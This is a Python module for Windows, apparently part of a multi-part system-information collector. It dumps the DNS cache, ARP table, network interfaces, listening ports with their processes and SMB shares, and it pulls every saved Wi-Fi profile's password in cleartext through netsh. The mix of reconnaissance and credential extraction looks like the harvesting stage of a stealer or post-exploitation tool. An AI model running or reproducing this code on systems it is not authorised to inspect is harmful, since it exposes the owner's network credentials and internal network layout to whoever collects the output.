import subprocess, socket, os, platform, os.path, json
import ctypes
import psutil, re


def system_info_part4():
    info_part_4 = {
        'interfaces': None,
        'arp-table': None,
        'ports': None,
        'DNS_cache': subprocess.run('ipconfig /displaydns', capture_output=True, text=True, encoding="cp866").stdout,
        'wifi_profiles': None,
        'smb_shares': None
    }

    result = {}

    for name, addrs in psutil.net_if_addrs().items():
        ipv4 = next((a.address for a in addrs if a.family == socket.AF_INET), None)
        mask = next((a.netmask for a in addrs if a.family == socket.AF_INET), None)
        mac = next((a.address for a in addrs if a.family == psutil.AF_LINK), None)
        result[name] = {"ipv4": ipv4, "netmask": mask, "mac": mac}

    info_part_4['interfaces'] = result

    res = subprocess.run("arp -a", capture_output=True, text=True, encoding="cp866").stdout

    arp_devices = []

    for line in res.splitlines():
        parts = line.split()

        if len(parts) == 3:
            ip, mac, arp_type = parts

            if ip[0].isdigit():
                if "дин" in arp_type.lower() or "dyn" in arp_type.lower():
                    clean_type = "dynamic"
                elif "ста" in arp_type.lower() or "stat" in arp_type.lower():
                    clean_type = "static"
                else:
                    clean_type = arp_type

                arp_devices.append({
                    "ip": ip,
                    "mac": mac,
                    "type": clean_type
                })

    info_part_4['arp-table'] = arp_devices

    res = subprocess.run("netstat -ano", capture_output=True, text=True, encoding="cp866").stdout
    process_cache = {}

    info_part_4['ports'] = []

    for line in res.splitlines():
        parts = line.split()

        if not parts or parts[0] not in ("TCP", "UDP"):
            continue

        proto = parts[0]

        if proto == "TCP" and parts[3] == "LISTENING":
            local_raw = parts[1]
            state = parts[3]
            pid = int(parts[4])
        elif proto == "UDP":
            local_raw = parts[1]
            state = "LISTENING"
            pid = int(parts[3])
        else:
            continue

        local_ip, _, local_port = local_raw.rpartition(":")

        if pid == 0:
            proc_name = "Idle (System)"
        elif pid in process_cache:
            proc_name = process_cache[pid]
        else:
            try:
                proc_name = psutil.Process(pid).name()
                process_cache[pid] = proc_name
            except (psutil.NoSuchProcess, psutil.AccessDenied, ValueError):
                proc_name = "Unknown / Access Denied"

        info_part_4['ports'].append({
            'proto': proto,
            'local_ip': local_ip,
            'local_port': local_port,
            'state': state,
            'pid': pid,
            'process_name': proc_name
        })

    wlan_result = subprocess.run('netsh wlan show profiles', capture_output=True, text=True, encoding='cp866')

    if 'профиль не настроен' in wlan_result.stdout.lower() or 'no wireless' in wlan_result.stdout.lower():
        info_part_4['wifi_profiles'] = []
    else:
        info_part_4['wifi_profiles'] = []
        res_profiles = subprocess.run("netsh wlan show profiles", capture_output=True, text=True, encoding="cp866").stdout

        ssids = []
        for line in res_profiles.splitlines():
            if "Все профили пользователей" in line or "All User Profile" in line:
                ssid = line.split(":", 1)[1].strip()
                ssids.append(ssid)

        for ssid in ssids:
            res_password = subprocess.run(f'netsh wlan show profile "{ssid}" key=clear', capture_output=True, text=True, encoding="cp866").stdout

            password = None
            for line in res_password.splitlines():
                if "Содержимое ключа" in line or "Key Content" in line:
                    password = line.split(":", 1)[1].strip()
                    break

            info_part_4['wifi_profiles'].append({
                'ssid': ssid,
                'password': password
            })

    smb_shares = []
    smb_result = subprocess.run('net share', capture_output=True, text=True, encoding='cp866').stdout
    for line in smb_result.splitlines():
        parts = line.split()
        if len(parts) >= 2 and parts[0] not in ('Share', '-----', 'The'):
            share_name = parts[0]
            if share_name.endswith('$') and share_name in ('C$', 'ADMIN$', 'IPC$'):
                continue
            share_path = parts[1] if len(parts) > 1 else ''
            smb_shares.append({'name': share_name, 'path': share_path})
    info_part_4['smb_shares'] = smb_shares

    return info_part_4